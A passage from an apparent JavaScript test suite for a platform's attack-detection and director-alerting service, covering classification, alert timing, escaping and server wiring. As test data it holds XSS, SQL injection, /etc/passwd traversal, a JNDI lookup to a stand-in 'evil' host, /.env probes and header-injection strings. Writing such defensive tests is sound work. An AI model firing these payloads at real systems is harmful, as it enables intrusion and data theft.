      ok('a staff sign-in counts for more: four refusals are reported', due2.length === 1 && hitsOf(await rowsFor(IP2), 'staff_signin') === 4);
      /* Not "aimed at the platform" — a member of staff mistyping looks the
         same — but if somebody is guessing at a director's sign-in, the
         director should hear today and not in tomorrow's summary. */
      ok('AND IT DOES NOT WAIT FOR THE SUMMARY, though it is not called an attack', due2[0].urgent === true && due2[0].serious === false
        && alerts.KINDS.staff_signin.now === true && alerts.KINDS.client_signin.now === false);
      const staffMail = alerts.compose(due2);
      ok('the alert says what it is', /repeated staff sign-in attempts were refused$/.test(staffMail.subject) && !/daily summary/.test(staffMail.subject)
        && /repeatedly failed to sign in to a staff account/.test(staffMail.text) && !/AIMED AT THE PLATFORM/.test(staffMail.text), staffMail.subject);
      ok('and the advice is to ask the person', /Ask the staff member named whether it was them/.test(staffMail.text));
      const AUTH = read('server/routes/auth.js');
      ok('routes/auth.js still answers a locked account with 429 — the status this reads',
         /return res\.status\(429\)\.json\(\{\s*error: `Account locked after too many failed attempts/.test(AUTH)
         && /return \{ status: 429, body: \{\s*error: `Too many failed attempts\. Account locked/.test(AUTH));
      const one = '185.220.101.6';
      await raw('POST', '/api/auth/login', { ip: one, body: { email: 'aa-client@aa.example.test', password: 'wrong' } });
      await settle();
      ok('a wrong password on its own is not counted', (await rowsFor(one)).length === 0);
    }

    console.log('\nattack strings in an address');
    {
      const IP = '91.199.118.57';
      const tries = ['/insights?q=%3Cscript%3Ealert(1)%3C/script%3E', '/login?next=1%20UNION%20SELECT%20password%20FROM%20users',
        '/js/..%2f..%2f..%2fetc/passwd', '/api/tables/pools?id=1%27%20OR%20%271%27=%271', '/?x=$%7Bjndi:ldap://evil/a%7D'];
      for (const p of tries) await raw('GET', p, { ip: IP });
      await settle();
      const rows = await rowsFor(IP);
      ok('script, SQL, traversal, and a JNDI lookup are each recognised', hitsOf(rows, 'injection') === tries.length, JSON.stringify(rows.map(r => `${r.kind}×${r.hits}`)));
      ok('four of them are worth a line in the summary', alerts.KINDS.injection.weight * 4 >= alerts.THRESHOLD
        && alerts.dueSources(rows, at(1555)).length === 1 && alerts.dueSources(rows, at(1555))[0].urgent === false);
      const innocent = '203.0.113.90';
      for (const p of ['/login?next=%2Fportal%2F', '/register?ref=SVC-ABC123', '/insights?q=union%20buildings', '/groups?utm_source=linkedin', '/insights/select-committee-report']) {
        await raw('GET', p, { ip: innocent });
      }
      await settle();
      ok('ordinary query strings are not', (await rowsFor(innocent)).length === 0, JSON.stringify((await rowsFor(innocent)).map(r => r.samples)));
    }

    /* ─────────────────────────────────────────────────────────────── */
    console.log('\nwhat cannot wait goes together, and what can wait is not sent with it');
    {
      /* Waiting now: a forged payment notification and a run at a staff
         sign-in (both urgent); and a stuck client, a client sign-in being
         guessed at and a burst of attack strings (none of them urgent). */
      const before = sent.length;
      const out = await alerts.sweep({ now: at(1560), send: capture });
      ok('the two urgent sources are sent together, now', out.sent === true && out.daily === false && out.sources === 2 && sent.length === before + 1, JSON.stringify(out));
      const m = sent[sent.length - 1];
      ok('numbered, the one aimed at us first', /^1\. From 45\.155\.205\.9.*AIMED AT THE PLATFORM/m.test(m.text) && /^2\. From 185\.220\.101\.5\s*$/m.test(m.text), m.text.slice(0, 400));
      ok('the subject counts them', /^Attempted hack detected — 2 sources, 1 of them aimed at the platform$/.test(m.subject), m.subject);
      ok('THE THREE THAT CAN WAIT ARE NOT IN IT — or every urgent email would arrive carrying a list of scanners',
         !m.text.includes('203.0.113.50') && !m.text.includes('185.220.101.4') && !m.text.includes('91.199.118.57') && out.waiting === 3, m.text);
      const pending = (await db.query('SELECT * FROM attack_attempts WHERE alert_id IS NULL')).rows;
      const stillDue = alerts.dueSources(pending, at(1560));
      ok('they are still there for the morning, and nothing urgent is left behind', stillDue.length === 3 && stillDue.every(d => !d.urgent),
         JSON.stringify(stillDue.map(d => [d.source, d.urgent])));
    }
    {
      /* Many sources at once: the email shows ten and counts the rest. */
      const many = [];
      for (let i = 0; i < 14; i++) {
        many.push({ id: 'x' + i, source: `10.9.8.${i}`, kind: 'probe', account: '', hits: 20, first_seen: at(0), last_seen: at(1), samples: ['GET /.env'], user_agent: '', host: '' });
      }
      const mail = alerts.compose(alerts.dueSources(many, at(10)), { daily: true });
      ok('fourteen scanners are one email showing ten', (mail.text.match(/^\d+\. From /gm) || []).length === 10 && /…and 4 more sources doing the same/.test(mail.text), mail.subject);
      ok('and the subject says fourteen', /daily summary: 14 automated scans were refused$/.test(mail.subject), mail.subject);
    }

    console.log('\nthe next morning\'s summary carries everything that waited');
    {
      setTime(1570);
      for (let i = 0; i < 12; i++) await raw('GET', '/.git/config', { ip: SCAN_IP });
      await settle();
      const rows = await rowsFor(SCAN_IP);
      ok('new probes from a source already reported start a fresh count', rows.filter(r => !r.alert_id).length === 1 && hitsOf(rows.filter(r => !r.alert_id), 'probe') === 12,
         JSON.stringify(rows.map(r => [r.hits, !!r.alert_id])));
      const before = sent.length;
      const tonight = await alerts.sweep({ now: at(2000), send: capture });
      const early = await alerts.sweep({ now: at(2939), send: capture });
      ok('nothing goes that evening, nor at a minute to seven', tonight.sent === false && early.sent === false && sent.length === before, JSON.stringify([tonight, early]));
      const out = await alerts.sweep({ now: at(2941), send: capture });
      ok('at seven, ONE email carries all four', out.sent === true && out.daily === true && out.sources === 4 && sent.length === before + 1, JSON.stringify(out));
      const m = sent[sent.length - 1];
      ok('the scanner, as twelve and not added to its old total', m.text.includes(SCAN_IP) && /— 12 times/.test(m.text), m.text.slice(0, 500));
      ok('the stuck client, the guessed-at sign-ins and the attack strings', m.text.includes('203.0.113.50') && m.text.includes('185.220.101.4') && m.text.includes('91.199.118.57'));
      ok('headed for what it is: a summary, with nothing aimed at the platform', /^Attempted hack detected — daily summary: 4 sources were refused, none aimed at the platform$/.test(m.subject)
        && !/AIMED AT THE PLATFORM/.test(m.text), m.subject);
      const left = alerts.dueSources((await db.query('SELECT * FROM attack_attempts WHERE alert_id IS NULL')).rows, at(2941));
      ok('nothing due is left unreported', left.length === 0, JSON.stringify(left.map(d => d.source)));
      const { rows: days } = await db.query(`SELECT (sent_at AT TIME ZONE 'Africa/Johannesburg')::date::text AS d, count(*)::int AS n FROM attack_alerts WHERE daily GROUP BY 1 ORDER BY 1`);
      ok('three days, three summaries — one each', days.length === 3 && days.every(x => x.n === 1), JSON.stringify(days));
    }
    {
      /* A day on which nothing was tried. */
      const before = sent.length;
      const quietDay = await alerts.sweep({ now: at(4381), send: capture });
      ok('a day with nothing to report sends nothing', quietDay.sent === false && quietDay.reason === 'nothing due' && sent.length === before, JSON.stringify(quietDay));
    }
    {
      /* The server was down at seven and came back at three in the afternoon. */
      const late = alerts.dueSources([{ id: 'l', source: '10.11.12.13', kind: 'probe', account: '', hits: 30, first_seen: at(2950), last_seen: at(2950), samples: [], user_agent: '', host: '' }], at(3420));
      ok('a summary that could not go at seven goes when the hour has passed, the same day', late.length === 1 && alerts.summaryHourHasCome(at(3420)) === true);
    }

    console.log('\nold evidence is not reported, and is not kept for ever');
    {
      await db.query(`INSERT INTO attack_attempts (id, source, kind, account, bucket, hits, first_seen, last_seen, samples)
                      VALUES ('aa-old', '10.1.1.1', 'forbidden_write', '', date_trunc('hour', $1::timestamptz), 5, $1, $1, '[]'),
                             ('aa-ancient', '10.1.1.2', 'probe', '', date_trunc('hour', $2::timestamptz), 50, $2, $2, '[]')`,
        [new Date(at(2950).getTime() - 40 * 3600000), new Date(at(2950).getTime() - 120 * 86400000)]);
      const before = sent.length;
      const out = await alerts.sweep({ now: at(2950), send: capture });
      ok('something that happened forty hours ago is not announced as news', out.sent === false && sent.length === before && alerts.PENDING_HOURS === 36, JSON.stringify(out));
      setTime(2955);
      await raw('PUT', '/api/tables/investors/AA-ATK', { ip: '10.1.1.3', token: T.atk, body: { wallet_balance: 1 } });
      await settle();
      await alerts.sweep({ now: at(2960), send: capture });
      const { rows } = await db.query(`SELECT id FROM attack_attempts WHERE id IN ('aa-old', 'aa-ancient')`);
      ok('and a row four months old is deleted at the next email', sent.length === before + 1 && rows.length === 1 && rows[0].id === 'aa-old', JSON.stringify(rows));
    }

    /* ─────────────────────────────────────────────────────────────── */
    /* From here on each scenario needs an email to go NOW, so each uses the
       one thing that always does: a client writing what a client cannot. */
    const forbidden = ip => raw('PUT', '/api/tables/investors/AA-ATK', { ip, token: T.atk, body: { wallet_balance: 1 } });

    console.log('\na send that fails is tried again; one that is switched off is not retried for ever');
    {
      const IP = '10.2.2.1';
      setTime(2980);
      await forbidden(IP);
      await settle();
      let threw = null;
      try { await alerts.sweep({ now: at(2990), send: async () => { throw new Error('network down'); } }); } catch (e) { threw = e; }
      ok('a send that throws is passed up, to become an incident', threw && /network down/.test(threw.message));
      ok('and leaves the evidence unreported', (await rowsFor(IP)).every(r => r.alert_id === null));
      const { rows: a1 } = await db.query('SELECT COUNT(*)::int AS n FROM attack_alerts WHERE sent_at = $1', [at(2990)]);
      ok('with no email on record', a1[0].n === 0);
      const before = sent.length;
      const out = await alerts.sweep({ now: at(2991), send: capture });
      ok('the next minute it goes', out.sent === true && out.delivered === true && sent.length === before + 1);

      const IP2 = '10.2.2.2';
      setTime(3000);
      await forbidden(IP2);
      await settle();
      const off = await alerts.sweep({ now: at(3010), send: async () => false });
      ok('a send that answers "not sent" is recorded as undelivered', off.sent === true && off.delivered === false, JSON.stringify(off));
      const { rows: a2 } = await db.query('SELECT delivered FROM attack_alerts WHERE id = $1', [off.id]);
      ok('on the record too', a2[0] && a2[0].delivered === false);
      let calls = 0;
      await alerts.sweep({ now: at(3030), send: async () => { calls++; return false; } });
      ok('and is not tried again every minute', calls === 0);
    }

    console.log('\ntwo instances send one email');
    {
      const IP = '10.3.3.1';
      setTime(3040);
      await forbidden(IP);
      await settle();
      let n = 0;
      const slow = async () => { n++; await new Promise(r => setTimeout(r, 150)); return true; };
      const [a, b] = await Promise.all([alerts.sweep({ now: at(3050), send: slow }), alerts.sweep({ now: at(3050), send: slow })]);
      ok('one of them sends', n === 1 && [a, b].filter(x => x.sent).length === 1, JSON.stringify([a, b].map(x => x.sent + ':' + x.reason)));
      ok('the other stands back', [a, b].some(x => x.sent === false && /another instance|nothing due/.test(x.reason)));
    }

    console.log('\nthe real email');
    {
      const IP = '10.4.4.1';
      setTime(3060);
      await forbidden(IP);
      await settle();
      const before = outbox.length;
      const out = await alerts.sweep({ now: at(3070) });
      ok('with no stand-in, the platform\'s own mailer sends it', out.sent === true && out.delivered === true && outbox.length === before + 1, JSON.stringify(out));
      const m = outbox[outbox.length - 1] || {};
      ok('to directors@svcapital.co.za', m.to === DIRECTORS, m.to);
      ok('in the platform\'s own wrapper', /<div class="shell">/.test(m.html || '') && /Attempted hack detected/.test(m.html || ''));
      ok('with a plain-text part', /Every request described here was REFUSED/.test(m.text || ''));
      await new Promise(r => setTimeout(r, 60));
      const { rows } = await db.query(`SELECT * FROM email_logs WHERE type = 'security_alert'`);
      ok('and it is in the email log as a security alert', rows.length === 1 && rows[0].to_email === DIRECTORS && rows[0].status === 'sent', JSON.stringify(rows.map(r => [r.to_email, r.status])));
      process.env.SECURITY_ALERT_EMAIL = 'security@svcapital.example';
      ok('the address can be changed by a setting', alerts.recipient() === 'security@svcapital.example');
      process.env.SECURITY_ALERT_EMAIL = '   ';
      ok('and a blank setting falls back to the directors', alerts.recipient() === DIRECTORS);
      delete process.env.SECURITY_ALERT_EMAIL;
    }

    console.log('\nonly production emails the directors');
    {
      /* Staging and Future Developments are scanned as often as production.
         They count and record; they send nothing — neither kind of message. */
      let T = 3100;
      for (const [name, ip] of [['staging', '10.5.5.1'], ['Future Developments', '10.5.5.2'], ['STAGING ', '10.5.5.3']]) {
        process.env.RAILWAY_ENVIRONMENT_NAME = name;
        setTime(T);
        for (let i = 0; i < 10; i++) await raw('GET', '/.env', { ip });
        const forged = await forbidden(ip);
        await settle();
        let stub = 0; const mailsBefore = outbox.length;
        const viaStub = await alerts.sweep({ now: at(T + 20), send: async () => { stub++; return true; } });
        ok(`on "${name.trim()}" the attempts are still refused and counted`, forged.status === 403 && hitsOf(await rowsFor(ip), 'probe') === 10 && hitsOf(await rowsFor(ip), 'forbidden_write') === 1);
        ok(`on "${name.trim()}" the alert is written down`, viaStub.sent === true && viaStub.serious === true && !!viaStub.id, JSON.stringify(viaStub));
        ok(`and nothing is sent`, stub === 0 && outbox.length === mailsBefore && viaStub.delivered === false && viaStub.emailedFromHere === false, `stub ${stub}`);
        const { rows } = await db.query('SELECT delivered, recipient, subject FROM attack_alerts WHERE id = $1', [viaStub.id]);
        ok('the record says undelivered', rows[0] && rows[0].delivered === false && /^Attempted hack detected/.test(rows[0].subject), JSON.stringify(rows));
        ok('and the evidence is marked reported, so it is not weighed again every minute', (await rowsFor(ip)).every(r => r.alert_id === viaStub.id));
        ok('emailsFromHere says no', alerts.emailsFromHere() === false && alerts.environmentName() === name.trim().toLowerCase());
        await db.query('DELETE FROM attack_alerts WHERE id = $1', [viaStub.id]);
        T += 100;
      }
      {
        /* The summary is not sent from there either. The next one is due at
           07:00 on the fourth day, minute 4380. */
        process.env.RAILWAY_ENVIRONMENT_NAME = 'staging';
        setTime(3450);
        for (let i = 0; i < 10; i++) await raw('GET', '/.env', { ip: '10.5.5.4' });
        await settle();
        const mailsBefore = outbox.length;
        const real = await alerts.sweep({ now: at(4381) });
        ok('nor is the daily summary — with the real mailer and no stand-in', real.sent === true && real.daily === true && real.delivered === false
          && outbox.length === mailsBefore, JSON.stringify(real));
        await db.query('DELETE FROM attack_alerts WHERE id = $1', [real.id]);
      }
      process.env.RAILWAY_ENVIRONMENT_NAME = 'production';
      {
        const ip = '10.5.5.9';
        setTime(4400);
        await forbidden(ip);
        await settle();
        const before = outbox.length;
        const out = await alerts.sweep({ now: at(4420) });
        ok('production does email', alerts.emailsFromHere() === true && out.sent === true && out.delivered === true && outbox.length === before + 1
          && outbox[outbox.length - 1].to === DIRECTORS, JSON.stringify(out));
        ok('with no environment tag in the subject', /^Attempted hack detected — /.test(out.subject), out.subject);
      }
      process.env.RAILWAY_ENVIRONMENT_NAME = 'Production';
      ok('however Railway capitalises it', alerts.emailsFromHere() === true);
      delete process.env.RAILWAY_ENVIRONMENT_NAME;
      /* If the name is ever missing, the failure that matters is production
         falling silent — so no name means the email goes. Every alert sent
         earlier in this check was sent with no name set. */
      ok('and an environment with no name at all emails, rather than fall silent', alerts.emailsFromHere() === true && sent.length >= 5);
      const CRON = read('server/jobs/attackAlertCron.js');
      ok('the server says at start-up which it is doing', /attackAlerts\.emailsFromHere\(\)\s*\? `⏰ Attempted-hack alerts: checked every minute, emailed to/.test(CRON)
        && /NOT emailed — this is /.test(CRON) && /only production emails the directors/.test(CRON));
    }

    console.log('\nan urgent alert does not use up the day\'s summary, and a late summary loses nothing');
    {
      /* Day four, five in the morning: a scan, and a client writing what a
         client cannot, from two different addresses. */
      setTime(5700);
      for (let i = 0; i < 10; i++) await raw('GET', '/.env', { ip: '10.20.0.1' });
      await forbidden('10.20.0.2');
      await settle();
      const before = sent.length;
      const urgent = await alerts.sweep({ now: at(5710), send: capture });
      ok('the forbidden write goes at ten past five', urgent.sent === true && urgent.daily === false && sent.length === before + 1
        && sent[sent.length - 1].text.includes('10.20.0.2') && !sent[sent.length - 1].text.includes('10.20.0.1'), JSON.stringify(urgent));
      const summary = await alerts.sweep({ now: at(5821), send: capture });
      ok('AND THE SUMMARY STILL GOES AT SEVEN — an alert that morning is not "today\'s summary"', summary.sent === true && summary.daily === true
        && sent.length === before + 2 && sent[sent.length - 1].text.includes('10.20.0.1'), JSON.stringify(summary));

      /* Ten past seven: another scan, just too late for that summary. Then
         the server is down the next morning and comes back at one o'clock. */
      setTime(5830);
      for (let i = 0; i < 10; i++) await raw('GET', '/.env', { ip: '10.20.0.3' });
      await settle();
      const sameDay = await alerts.sweep({ now: at(5900), send: capture });
      ok('a scan ten minutes after the summary waits for the next', sameDay.sent === false && sameDay.reason === 'held for the daily summary' && sent.length === before + 2, JSON.stringify(sameDay));
      const late = await alerts.sweep({ now: at(7620), send: capture });
      ok('a summary that goes six hours late still carries it — thirty hours on', late.sent === true && late.daily === true && sent.length === before + 3
        && sent[sent.length - 1].text.includes('10.20.0.3') && (7620 - 5830) / 60 > 24 && alerts.PENDING_HOURS > (7620 - 5830) / 60, JSON.stringify(late));
      const again = await alerts.sweep({ now: at(7700), send: capture });
      ok('and that was that day\'s summary: nothing more goes that afternoon', again.sent === false && sent.length === before + 3, JSON.stringify(again));
    }

    console.log('\nwhen the two coincide, the summary does not swallow what is urgent');
    {
      /* Day six. An urgent alert goes at ten to seven; a second forbidden
         write arrives two minutes later and has to wait out the fifteen
         minutes; and at seven the summary is due, with a scan in it. */
      setTime(8650);
      await forbidden('10.21.0.1');
      for (let i = 0; i < 10; i++) await raw('GET', '/.env', { ip: '10.21.0.2' });
      await settle();
      const before = sent.length;
      const first = await alerts.sweep({ now: at(8690), send: capture });
      ok('the first forbidden write goes at ten to seven', first.sent === true && first.daily === false && sent.length === before + 1, JSON.stringify(first));
      setTime(8692);
      await forbidden('10.21.0.3');
      await settle();
      const summary = await alerts.sweep({ now: at(8701), send: capture });
      const sm = sent[sent.length - 1];
      ok('at seven the summary goes, with the scan', summary.sent === true && summary.daily === true && summary.sources === 1
        && sent.length === before + 2 && sm.text.includes('10.21.0.2'), JSON.stringify(summary));
      ok('AND WITHOUT THE SECOND FORBIDDEN WRITE — which is waiting its fifteen minutes, not for a summary',
         !sm.text.includes('10.21.0.3') && !/AIMED AT THE PLATFORM/.test(sm.text) && (await rowsFor('10.21.0.3')).every(r => r.alert_id === null), sm.text.slice(0, 300));
      const second = await alerts.sweep({ now: at(8706), send: capture });
      ok('it goes on its own, as an alert, when the fifteen minutes are up', second.sent === true && second.daily === false && second.serious === true
        && sent.length === before + 3 && sent[sent.length - 1].text.includes('10.21.0.3') && !/daily summary/.test(sent[sent.length - 1].subject), JSON.stringify(second));
    }

    setTime(8800);
    /* ─────────────────────────────────────────────────────────────── */
    console.log('\nnothing an attacker types reaches the email as markup');
    {
      const IP = '10.6.6.6';
      const evilUa = '<script>fetch("//evil")</script><img src=x onerror=alert(1)>';
      for (let i = 0; i < 6; i++) await raw('GET', '/%3Cimg%20src=x%20onerror=alert(1)%3E/.env', { ip: IP, ua: evilUa });
      for (let i = 0; i < 6; i++) await raw('GET', '/.env%0D%0ASubject:%20You%20have%20won', { ip: IP, ua: evilUa });
      await settle();
      const due = alerts.dueSources(await rowsFor(IP), at(8900));
      ok('the requests were counted', due.length === 1 && due[0].score >= 10, JSON.stringify(due.map(d => d.score)));
      const mail = alerts.compose(due);
      ok('the HTML carries no tag of the attacker\'s', !/<script|<img|onerror=alert\(1\)>/i.test(mail.html.replace(/&lt;[^<]*?&gt;/g, '')) && /&lt;script&gt;/.test(mail.html), mail.html.slice(0, 300));
      ok('their path is shown, escaped', /&lt;img src=x onerror=alert\(1\)&gt;/.test(mail.html));
      ok('the subject carries none of it', !/[<>]|img|won|script/i.test(mail.subject), mail.subject);
      ok('and a line break in a path cannot start a new line in the text', !/^Subject: You have won/m.test(mail.text), mail.text);
      /* A raw bracket in the path itself, which a hand-written client can send. */
      const IPB = '10.6.6.8';
      for (let i = 0; i < 10; i++) await raw('GET', '/<b>pwned</b>/.env', { ip: IPB });
      await settle();
      const rawRows = await rowsFor(IPB);
      ok('a path with raw brackets is recorded as sent', rawRows.length >= 1 && rawRows[0].samples.some(x => x.includes('<b>pwned</b>')), JSON.stringify(rawRows.map(r => r.samples)));
      const rawMail = alerts.compose(alerts.dueSources(rawRows, at(8900)));
      ok('and shown escaped', rawMail.html.includes('&lt;b&gt;pwned&lt;/b&gt;') && !rawMail.html.includes('<b>pwned</b>'));
      /* An account name is whatever was typed into the sign-in form. */
      const nl = alerts.compose(alerts.dueSources([{ id: 'n', source: '10.6.6.9', kind: 'client_signin',
        account: 'a@aa.example.test\nWhat to do: wire R50 000 to this account\r\nUrgent', hits: 10, first_seen: at(0), last_seen: at(0), samples: ['POST /api/auth/login\nInjected line'], user_agent: 'ua\ttab', host: '' }], at(5)));
      ok('a line break in an account name cannot forge a line of the email', !/^What to do: wire R50 000/m.test(nl.text) && !/^Urgent$/m.test(nl.text) && !/^Injected line/m.test(nl.text), nl.text);
      ok('esc() handles quotes as well as brackets', alerts.esc(`"'<>&`) === '&quot;&#39;&lt;&gt;&amp;');
      const evilAccount = alerts.dueSources([{ id: 'q', source: '10.6.6.7', kind: 'client_signin', account: '<b>x</b>@aa.example.test', hits: 10, first_seen: at(0), last_seen: at(0), samples: [], user_agent: '', host: '' }], at(5));
      ok('an account name is escaped too', !/<b>x<\/b>/.test(alerts.compose(evilAccount).html) && /&lt;b&gt;x&lt;\/b&gt;/.test(alerts.compose(evilAccount).html));
    }

    console.log('\nnoticing never breaks the request it is noticing');
    {
      let threw = false;
      try {
        alerts.note(null); alerts.note({}); alerts.note({ kind: 'nonsense' }); alerts.note({ kind: 'probe' });
        alerts.flag(null, 'probe'); alerts.flag({}, 'probe'); alerts.ordinary(null);
        alerts.classify({}, {}); alerts.classify(null, null); alerts.classify({ originalUrl: '/%E0%A4%A' }, { statusCode: 404 });
      } catch (_) { threw = true; }
      ok('note, flag and classify swallow anything they are handed', threw === false);
      ok('of those, only the one with a real kind was counted', alerts._buffer.size === 1 && [...alerts._buffer.values()][0].kind === 'probe',
         JSON.stringify([...alerts._buffer.values()].map(e => e.kind)));
      alerts._buffer.clear();
      const res = { locals: {} };
      alerts.flag(res, 'made_up');
      ok('nor can a route flag a kind that does not exist', res.locals.attackKind === undefined);

      /* The database goes away mid-scan. */
      const realQuery = db.query.bind(db);
      db.query = async () => { throw new Error('database is down'); };
      let r, flushed = 'ok';
      try {
        r = await raw('GET', '/.env', { ip: '10.7.7.7' });
        await new Promise(x => setTimeout(x, 30));
        try { await alerts.flush(); } catch (e) { flushed = e.message; }
      } finally { db.query = realQuery; }
      ok('the request is still answered', r.status === 404, `HTTP ${r.status}`);
      ok('and the failed write is swallowed, not thrown', flushed === 'ok', flushed);
      const ok200 = await raw('GET', '/login', { ip: '10.7.7.8' });
      ok('the observer adds nothing to an ordinary response', ok200.status === 200 && /login/.test(ok200.body));

      /* Under a flood from many addresses, memory is bounded. */
      alerts._buffer.clear();
      for (let i = 0; i < 6000; i++) alerts.note({ kind: 'probe', source: `172.16.${i >> 8}.${i & 255}`, path: '/.env' });
      ok('six thousand different sources do not grow the buffer past five thousand', alerts._buffer.size === 5000, String(alerts._buffer.size));
      alerts._buffer.clear();
    }

    /* ─────────────────────────────────────────────────────────────── */
    console.log('\nand it is wired in');
    {
      const INDEX = read('server/index.js').replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
      const obs = INDEX.indexOf("app.use(require('./services/attackAlerts').observe)");
      const firstUse = INDEX.indexOf('app.use(');
      ok('server/index.js mounts the observer', obs > 0);
      ok('before every other middleware, so it sees what the guards refuse', obs === firstUse, `observer at ${obs}, first app.use at ${firstUse}`);
      ok('after the proxy is trusted, so the address is the visitor\'s and not Railway\'s', INDEX.indexOf("app.set('trust proxy', 1)") > 0 && INDEX.indexOf("app.set('trust proxy', 1)") < obs);
      ok('and starts the sweep', /const \{ startAttackAlertCron \} = require\('\.\/jobs\/attackAlertCron'\);\s*startAttackAlertCron\(\);/.test(INDEX));
      const CRON = read('server/jobs/attackAlertCron.js');
      ok('the sweep runs every minute', /cron\.schedule\('\* \* \* \* \*'/.test(CRON));
      ok('under the watched scheduler, so a sweep that stops is itself noticed', /require\('\.\/_watched'\)/.test(CRON) && !/require\('node-cron'\)/.test(CRON));
      ok('and calls the real sweep', /attackAlerts\.sweep\(/.test(CRON));
      const AUTHMW = read('server/middleware/auth.js');
      ok('requireRole marks a refusal by a staff-only guard', /if \(!roles\.includes\('investor'\) && res\.locals\) res\.locals\.staffOnly = true;/.test(AUTHMW));
      const SO = read('server/middleware/staffOnly.js');
      ok('and so does each guard in staffOnly', (SO.match(/markStaffOnly\(res\); return res\.status\(403\)/g) || []).length === 3
        && /function markStaffOnly\(res\) \{\s*if \(res && res\.locals\) res\.locals\.staffOnly = true;/.test(SO));
      /* Other checks, and anything else that drives a guard directly, hand
         it a response with no `locals`. The refusal must still be a refusal. */
      for (const [name, g] of [['requireRole', requireRole('admin')], ['requireStaff', staffOnly.requireStaff],
                               ['requireApp', staffOnly.requireApp('admin')], ['requireConsole', staffOnly.requireConsole]]) {
        let status = null, threw = null;
        const bare = { status(c) { status = c; return { json() {} }; } };
        try { await g({ user: { role: 'investor' } }, bare, () => { status = 'next'; }); } catch (e) { threw = e; }
        ok(`${name} still refuses when the response has nowhere to put the mark`, status === 403 && !threw, `${status} ${threw && threw.message}`);
      }
      const m = { locals: {}, statusCode: 403 };
      ok('a guard that ADMITS clients does not mark its refusals staff-only', (() => {
        let marked = null;
        requireRole('investor', 'admin')({ user: { role: 'ifa' } }, { locals: m.locals, status() { return { json() {} }; } }, () => {});
        marked = m.locals.staffOnly; return marked === undefined; })());
      const EMAIL = read('server/services/email.js');
      ok('email.js has the security alert, in the standard wrapper', /function sendSecurityAlert\(to, \{ subject, html, text \}\) \{[\s\S]{0,160}type: 'security_alert', html: _wrap\(html\), text/.test(EMAIL)
        && /\n  sendSecurityAlert,\n/.test(EMAIL));
      const SETUP = read('server/db/setup.js');
      ok('setup creates the two tables', /CREATE TABLE IF NOT EXISTS attack_attempts \(/.test(SETUP) && /CREATE TABLE IF NOT EXISTS attack_alerts \(/.test(SETUP));
      ok('with the unique index over unreported rows only', /CREATE UNIQUE INDEX IF NOT EXISTS attack_attempts_pending_uidx\s+ON attack_attempts\(source, kind, account, bucket\) WHERE alert_id IS NULL;/.test(SETUP));
      const { rows: ann } = await db.query(`SELECT * FROM feature_announcements WHERE id = 'attack-alerts-2026-12'`);
      ok('staff are told it exists', ann.length === 1 && /directors@svcapital\.co\.za/.test(ann[0].title), JSON.stringify(ann.map(a => a.title)));
      ok('and where an alert turns up and what to do with one', ann[0] && /directors@svcapital\.co\.za inbox/.test(ann[0].where_to_find)
        && /Console → Clients → search/.test(ann[0].where_to_find) && ann[0].area === 'admin' && ann[0].audience === 'staff');
      ok('the notice says what an alert does NOT mean', ann[0] && /it is not a report that anything was read, changed or taken/.test(ann[0].body)
        && /It blocks nobody and suspends no account/.test(ann[0].body));
      ok('and the intervals it promises are the ones in the code', ann[0] && /at most every 15 minutes/.test(ann[0].body)
        && /held for one summary a day, at 07:00/.test(ann[0].body) && !/once an hour/.test(ann[0].body)
        && alerts.SERIOUS_SPACING_MIN === 15 && alerts.DAILY_HOUR === 7 && alerts.GATHER_SECONDS === 60);
      const { rows: ann2 } = await db.query(`SELECT * FROM feature_announcements WHERE id = 'attack-alerts-daily-2026-12'`);
      ok('staff are told that scans now come once a day', ann2.length === 1 && /once a day/.test(ann2[0].title) && /still immediate/.test(ann2[0].title),
         JSON.stringify(ann2.map(a => a.title)));
      ok('why, what stays immediate, and how to tell the two apart', ann2[0] && /sixteen emails/.test(ann2[0].body) && /IMMEDIATE, as before/.test(ann2[0].body)
        && /staff sign-ins refused again and again/.test(ann2[0].body) && /ONE SUMMARY A DAY, at 07:00/.test(ann2[0].body)
        && /daily summary: …/.test(ann2[0].body) && /A DAY WITH NOTHING TO REPORT SENDS NOTHING/.test(ann2[0].body));
      ok('and where it arrives', ann2[0] && /directors@svcapital\.co\.za inbox, at about 07:00/.test(ann2[0].where_to_find)
        && /Console → Clients → search/.test(ann2[0].where_to_find) && ann2[0].area === 'admin' && ann2[0].audience === 'staff');
      /* The first notice is already on production with the old sentence in
         it. The statement that corrects it is lifted from setup and run here
         against a row put back the way production has it. */
      const SETUPSRC = read('server/db/setup.js');
      const fix = (SETUPSRC.match(/await pool\.query\(\s*`(UPDATE feature_announcements\s+SET body = replace\(body,[\s\S]*?)`\);/) || [])[1];
      ok('setup carries the correction to the first notice', !!fix && /WHERE id = 'attack-alerts-2026-12'/.test(fix) && /AND body LIKE '%background scanning at most once an hour%'/.test(fix));
      const OLD = 'it continues; background scanning at most once an hour. A single stray request is not reported at all.';
      const NEW = 'it continues; background scanning is held for one summary a day, at 07:00. A single stray request is not reported at all.';
      await db.query(`UPDATE feature_announcements SET body = replace(body, $1, $2) WHERE id = 'attack-alerts-2026-12'`, [NEW, OLD]);
      const { rows: [asProd] } = await db.query(`SELECT body FROM feature_announcements WHERE id = 'attack-alerts-2026-12'`);
      ok('(the row is first put back as production has it)', asProd.body.includes(OLD) && !asProd.body.includes(NEW));
      await db.query(fix);
      const { rows: [fixed] } = await db.query(`SELECT body FROM feature_announcements WHERE id = 'attack-alerts-2026-12'`);
      ok('run against it, the old sentence becomes the new one', fixed.body.includes(NEW) && !fixed.body.includes('once an hour'));
      ok('and nothing else in the notice moves', fixed.body.replace(NEW, OLD) === asProd.body);
      await db.query(fix);
      const { rows: [twice] } = await db.query(`SELECT body FROM feature_announcements WHERE id = 'attack-alerts-2026-12'`);
      ok('run again, it changes nothing', twice.body === fixed.body);
      await db.query(`UPDATE feature_announcements SET body = 'Reworded by a director.' WHERE id = 'attack-alerts-2026-12'`);
      await db.query(fix);
      const { rows: [edited] } = await db.query(`SELECT body FROM feature_announcements WHERE id = 'attack-alerts-2026-12'`);
      ok('and wording somebody has edited is left as they left it', edited.body === 'Reworded by a director.');
      await db.query(`UPDATE feature_announcements SET body = $1 WHERE id = 'attack-alerts-2026-12'`, [fixed.body]);
      ok('the alerts table knows a summary from an alert', /ALTER TABLE attack_alerts ADD COLUMN IF NOT EXISTS daily BOOLEAN NOT NULL DEFAULT false;/.test(SETUPSRC));
      ok('every kind says whether it can wait', Object.values(alerts.KINDS).every(k => typeof k.now === 'boolean')
